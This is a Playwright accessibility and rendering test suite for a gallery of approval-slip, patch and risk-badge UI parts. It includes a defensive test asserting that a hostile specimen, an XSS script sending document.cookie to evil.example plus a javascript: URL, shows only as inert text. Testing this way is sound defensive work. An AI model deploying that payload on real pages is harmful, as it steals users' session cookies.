// SPDX-License-Identifier: Apache-2.0
import AxeBuilder from '@axe-core/playwright';
import { expect, test, type Page } from '@playwright/test';
import { mkdirSync } from 'node:fs';
import { join } from 'node:path';
import { collectSecurityViolations, securityViolations } from '../support/audit';
import { atRest } from '../support/measure';
import { shotsDir, type Lang, type Theme } from '../support/shoot';

/**
 * The work-ticket parts (Phase 4b, Task 12) on their specimen page: /gallery exists in this test build only
 * (playwright.config.ts sets VITE_GALLERY). Every variant in light and dark, ja and en, at 1280 and 900, under
 * the strict CSP; axe finds nothing; the pictures are taken for a person to look at; forced colours, reduced
 * motion and 200% / 400% zoom are measured; the keyboard contract of the slip is driven for real.
 * The page is shown by the part's own words, so the Japanese run is a different page from the English one.
 */
const THEMES: Theme[] = ['light', 'dark'];
const LANGS: Lang[] = ['en', 'ja'];
const WIDTHS = [1280, 900];
const SPECIMENS = ['work', 'work-cords', 'risk', 'slips', 'patch', 'hostile'];
const TAGS = ['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'best-practice'];

async function open(page: Page, lang: Lang, theme: Theme, width = 1280, height = 900) {
  await page.setViewportSize({ width, height });
  await page.goto(`/gallery?lang=${lang}&theme=${theme}`);
  await page.locator('main[data-gallery]').waitFor();
  await page.evaluate(() => document.fonts.ready);
  await atRest(page);
}

const shot = (name: string) => {
  mkdirSync(shotsDir, { recursive: true });
  return join(shotsDir, `${name}.png`);
};

async function axeFindings(page: Page, skip: string[] = []): Promise<string[]> {
  const r = await new AxeBuilder({ page }).withTags(TAGS).disableRules(skip).analyze();
  expect(r.passes.length, 'axe passed nothing: the page is an empty shell').toBeGreaterThan(5);
  return r.violations.map(
    (v) => `${v.id} (${v.impact}): ${v.nodes.map((n) => n.target.join(' ')).join(' | ')}`,
  );
}

test.beforeEach(async ({ context }) => {
  await collectSecurityViolations(context);
});

test.afterEach(async ({ page }) => {
  expect(await securityViolations(page), 'CSP violations').toEqual([]);
});

for (const lang of LANGS)
  for (const theme of THEMES)
    for (const width of WIDTHS)
      test(`parts: ${theme}/${lang}/${width}: axe finds nothing in any variant, and it is photographed`, async ({
        page,
      }) => {
        const errors: string[] = [];
        page.on('pageerror', (e) => errors.push(e.message));
        page.on('console', (m) => m.type() === 'error' && errors.push(m.text()));
        await open(page, lang, theme, width);
        expect(await axeFindings(page), 'first paint').toEqual([]);
        await page.screenshot({ path: shot(`parts-${theme}-${lang}-${width}`), fullPage: true });
        if (width === 1280)
          for (const name of SPECIMENS)
            await page
              .locator(`[data-specimen="${name}"]`)
              .screenshot({ path: shot(`parts-${name}-${theme}-${lang}-${width}`) });
        // After the person answers the live slip: allowed, then put back and rejected.
        const work = page.locator('[data-specimen="work"]');
        await work
          .getByRole('button', { name: lang === 'en' ? 'Allow' : '許可', exact: true })
          .click();
        await atRest(page);
        expect(await axeFindings(page), 'allowed').toEqual([]);
        if (width === 1280)
          await work.screenshot({ path: shot(`parts-work-allowed-${theme}-${lang}-${width}`) });
        await work
          .getByRole('button', { name: lang === 'en' ? 'Put the slip back' : '伝票を戻す' })
          .click();
        await work
          .getByRole('button', { name: lang === 'en' ? 'Reject' : '拒否', exact: true })
          .click();
        await atRest(page);
        expect(await axeFindings(page), 'rejected').toEqual([]);
        if (width === 1280)
          await work.screenshot({ path: shot(`parts-work-rejected-${theme}-${lang}-${width}`) });
        // The page itself never scrolls sideways.
        expect(
          await page.evaluate(
            () => document.documentElement.scrollWidth - document.documentElement.clientWidth,
          ),
        ).toBeLessThanOrEqual(0);
        expect(errors).toEqual([]);
      });

test('keyboard: the slip puts the focus on Reject, Enter rejects, Enter never allows, Space allows', async ({
  page,
}) => {
  await open(page, 'en', 'light');
  const work = page.locator('[data-specimen="work"]');
  await work.getByRole('button', { name: 'Put the slip back' }).click();
  const reject = work.getByRole('button', { name: 'Reject', exact: true });
  const allow = work.getByRole('button', { name: 'Allow', exact: true });
  await expect(reject).toBeFocused();
  // Reject is on the left, Allow on the right.
  const [rb, ab] = [await reject.boundingBox(), await allow.boundingBox()];
  expect(rb!.x).toBeLessThan(ab!.x);
  await page.keyboard.press('Tab');
  await expect(allow).toBeFocused();
  await page.keyboard.press('Enter');
  await page.keyboard.press('Enter');
  await expect(work.locator('.fd-slip')).toHaveAttribute('data-state', 'pending');
  await page.keyboard.press('Space');
  await expect(work.locator('.fd-slip')).toHaveAttribute('data-state', 'approved');
  // The focus did not fall to the top of the page: it is on the slip.
  await expect(work.locator('.fd-slip')).toBeFocused();
  // Put back, Enter on the default focus turns it back.
  await work.getByRole('button', { name: 'Put the slip back' }).click();
  await expect(reject).toBeFocused();
  await page.keyboard.press('Enter');
  await expect(work.locator('.fd-slip')).toHaveAttribute('data-state', 'rejected');
});

test('keyboard: a long line and a long command scroll inside their blocks, which the Tab key reaches', async ({
  page,
}) => {
  await open(page, 'en', 'light');
  const blocks = page.locator('[data-specimen="hostile"] .fd-patch__scroll');
  await blocks.focus();
  await expect(blocks).toBeFocused();
  const facts = await blocks.evaluate((e) => ({
    sw: e.scrollWidth,
    cw: e.clientWidth,
    outline: getComputedStyle(e).outlineStyle,
  }));
  expect(facts.sw).toBeGreaterThan(facts.cw);
  expect(facts.outline).toBe('solid');
  for (let i = 0; i < 4; i++) await page.keyboard.press('ArrowRight');
  await expect.poll(() => blocks.evaluate((e) => e.scrollLeft)).toBeGreaterThan(0);
  // While it is scrolled, the sign of the line stays at the left edge of the block.
  const sign = await blocks.evaluate((e) => {
    const s = e
      .querySelector('.fd-patch__row[data-kind="add"] .fd-patch__sign')!
      .getBoundingClientRect();
    return Math.abs(s.left - e.getBoundingClientRect().left - 3);
  });
  expect(sign).toBeLessThan(4);
});

test('hostile text is text: nothing ran, nothing is an element, a link or a frame', async ({
  page,
}) => {
  await open(page, 'en', 'light');
  const hostile = page.locator('[data-specimen="hostile"]');
  expect(await hostile.locator('script, img, a, b, iframe, [onerror], [href]').count()).toBe(0);
  expect(
    await page.evaluate(() => (window as unknown as { __pwn?: unknown }).__pwn),
  ).toBeUndefined();
  await expect(hostile).toContainText(
    '<script>fetch("//evil.example/?c="+document.cookie)</script>',
  );
  await expect(hostile).toContainText('javascript:alert(1)');
  // A reversing character stays inside its own line: the words at the start of the next one are not moved.
  const order = await hostile.evaluate((root) => {
    const rows = [...root.querySelectorAll('.fd-patch__text')];
    const r = rows.find((e) => e.textContent!.startsWith('\u202E'))!;
    const next = r.closest('li')!.nextElementSibling!.getBoundingClientRect();
    const me = r.closest('li')!.getBoundingClientRect();
    return { sameLeft: next.left === me.left, below: next.top >= me.bottom - 1 };
  });
  expect(order).toEqual({ sameLeft: true, below: true });
});

for (const [zoom, width] of [
  ['200%', 640],
  ['400%', 320],
] as const)
  for (const lang of LANGS)
    test(`zoom ${zoom} (${width}px), ${lang}: no sideways scroll of the page, the buttons stay in view`, async ({
      page,
    }) => {
      await open(page, lang, 'light', width, 800);
      expect(
        await page.evaluate(
          () => document.documentElement.scrollWidth - document.documentElement.clientWidth,
        ),
      ).toBeLessThanOrEqual(0);
      const off = await page.evaluate(() =>
        [...document.querySelectorAll('.fd-slip__btn, .fd-risk, .fd-slip__word, .fd-slip__tool')]
          .filter((e) => e.getBoundingClientRect().right > window.innerWidth + 1)
          .map((e) => e.className),
      );
      expect(off).toEqual([]);
      expect(await axeFindings(page)).toEqual([]);
      await page.screenshot({
        path: shot(`parts-zoom${zoom.replace('%', '')}-${lang}-${width}`),
        fullPage: true,
      });
    });

for (const theme of THEMES)
  test(`forced colours (${theme}): the bands, the slip and the risk keep shape and words`, async ({
    page,
  }) => {
    await page.emulateMedia({ forcedColors: 'active', colorScheme: theme });
    await open(page, 'en', theme);
    const facts = await page.evaluate(() => {
      const one = (sel: string) => getComputedStyle(document.querySelector(sel)!);
      const add = one('.fd-patch__row[data-kind="add"]');
      const del = one('.fd-patch__row[data-kind="del"]');
      const slip = (state: string) => one(`.fd-slip[data-state="${state}"]`);
      return {
        add: [add.borderInlineStartStyle, add.borderInlineStartWidth],
        del: [del.borderInlineStartStyle, del.borderInlineStartWidth],
        approved: slip('approved').borderInlineStartStyle,
        rejected: slip('rejected').borderInlineStartStyle,
        cancelled: slip('cancelled').borderInlineStartStyle,
        pending: slip('pending').borderInlineStartStyle,
        approveBorder: one('.fd-slip__btn[data-act="approve"]').borderTopStyle,
        rejectBorder: one('.fd-slip__btn[data-act="reject"]').borderTopStyle,
        forced: matchMedia('(forced-colors: active)').matches,
        riskShapes: [...document.querySelectorAll('.fd-risk')].every(
          (r) => r.querySelector('svg') && r.textContent!.trim().length > 0,
        ),
      };
    });
    expect(facts.forced).toBe(true);
    expect(facts.add[0]).toBe('solid');
    expect(facts.del[0]).toBe('dashed');
    expect(facts.add[1]).toBe('4px');
    expect(new Set([facts.pending, facts.approved, facts.rejected, facts.cancelled]).size).toBe(3);
    expect(facts.rejected).toBe('dashed');
    expect(facts.cancelled).toBe('dotted');
    expect(facts.approveBorder).toBe('double');
    expect(facts.rejectBorder).toBe('solid');
    expect(facts.riskShapes).toBe(true);
    // The colours are the system's own here (axe's contrast arithmetic reads the page's colours, not the system's,
    // and fails the ledger's own send key the same way); everything else is checked.
    expect(await axeFindings(page, ['color-contrast'])).toEqual([]);
    await page.screenshot({ path: shot(`parts-forced-${theme}-en-1280`), fullPage: true });
    await page
      .locator('[data-specimen="slips"]')
      .screenshot({ path: shot(`parts-forced-slips-${theme}-en-1280`) });
  });

test('reduced motion: the slip does not move; with motion it moves once, when answered', async ({
  page,
}) => {
  await page.emulateMedia({ reducedMotion: 'reduce' });
  await open(page, 'en', 'light');
  const work = page.locator('[data-specimen="work"]');
  await expect(work.locator('.fd-slip')).toHaveAttribute('data-motion', 'reduce');
  await work.getByRole('button', { name: 'Allow', exact: true }).click();
  expect(
    await page.evaluate(() =>
      document.getAnimations().map((a) => (a as CSSAnimation).animationName ?? a.id),
    ),
  ).toEqual([]);

  await page.emulateMedia({ reducedMotion: 'no-preference' });
  await open(page, 'en', 'light');
  await expect(work.locator('.fd-slip')).toHaveAttribute('data-motion', 'full');
  // Not on the first draw.
  expect(
    await page.evaluate(() =>
      document
        .getAnimations()
        .some((a) => /^fd-slip/.test((a as CSSAnimation).animationName ?? '')),
    ),
  ).toBe(false);
  await work.getByRole('button', { name: 'Allow', exact: true }).click();
  expect(
    await page.evaluate(() =>
      document.getAnimations().some((a) => (a as CSSAnimation).animationName === 'fd-slip-close'),
    ),
  ).toBe(true);
});

test('design: no shadow, gradient, big corner or capitals; the perforation and the order say the state', async ({
  page,
}) => {
  for (const theme of THEMES) {
    await open(page, 'en', theme);
    const bad = await page.evaluate(() => {
      const out: string[] = [];
      const operator = getComputedStyle(document.documentElement)
        .getPropertyValue('--operator')
        .trim();
      for (const e of document.querySelectorAll(
        '.fd-slip, .fd-slip *, .fd-patch, .fd-patch *, .fd-risk, .fd-risk *',
      )) {
        const cs = getComputedStyle(e);
        const cls = (e as unknown as { className: string | { baseVal: string } }).className;
        const where = `${e.tagName.toLowerCase()}.${typeof cls === 'string' ? cls : cls.baseVal}`;
        if (cs.boxShadow !== 'none') out.push(`${where} box-shadow`);
        if (/gradient/.test(cs.backgroundImage)) out.push(`${where} gradient`);
        if (cs.textTransform !== 'none') out.push(`${where} text-transform`);
        for (const r of [
          cs.borderTopLeftRadius,
          cs.borderTopRightRadius,
          cs.borderBottomLeftRadius,
        ])
          if (parseFloat(r) > 6) out.push(`${where} radius ${r}`);
        const hex = operator.replace('#', '');
        const rgb = `rgb(${parseInt(hex.slice(0, 2), 16)}, ${parseInt(hex.slice(2, 4), 16)}, ${parseInt(hex.slice(4, 6), 16)})`;
        if (
          cs.color === rgb &&
          e.tagName !== 'svg' &&
          !(e as HTMLElement).closest('.fd-gal__model')
        )
          out.push(`${where} has the model's ink but is not the model's text`);
      }
      return out;
    });
    expect(bad, theme).toEqual([]);
  }
  const f = await page.evaluate(() => {
    const dash = (state: string) =>
      getComputedStyle(
        document.querySelector(`.fd-slip[data-state="${state}"] .fd-slip__perfline`)!,
      ).strokeDasharray;
    const font = (sel: string) => getComputedStyle(document.querySelector(sel)!).fontFamily;
    return {
      pending: dash('pending'),
      approved: dash('approved'),
      rejected: dash('rejected'),
      cancelled: dash('cancelled'),
      patchFont: font('.fd-patch__text'),
      toolFont: font('.fd-slip__tool'),
      riskFont: font('.fd-risk__word'),
    };
  });
  expect(new Set([f.pending, f.approved, f.rejected]).size).toBe(3);
  expect(f.approved).toMatch(/^7px,? 0px$|^7px 0px$/);
  expect(f.patchFont).toMatch(/Martian Mono|monospace/);
  expect(f.toolFont).not.toMatch(/Martian Mono/);
  expect(f.riskFont).not.toMatch(/Martian Mono/);
});

test.describe('detail at 3x (for looking at, not for asserting)', () => {
  test.use({ deviceScaleFactor: 3 });
  for (const theme of THEMES)
    test(`detail ${theme}: the cords of a piece of work and the edge of a slip`, async ({
      page,
    }) => {
      await open(page, 'en', theme);
      await page
        .locator('[data-specimen="work-cords"]')
        .screenshot({ path: shot(`parts-detail-cords-${theme}-x3`) });
      await page
        .locator('[data-variant="pending"]')
        .screenshot({ path: shot(`parts-detail-slip-pending-${theme}-x3`) });
      await page
        .locator('[data-variant="rejected"]')
        .screenshot({ path: shot(`parts-detail-slip-rejected-${theme}-x3`) });
      await page
        .locator('[data-specimen="risk"]')
        .screenshot({ path: shot(`parts-detail-risk-${theme}-x3`) });
    });
});
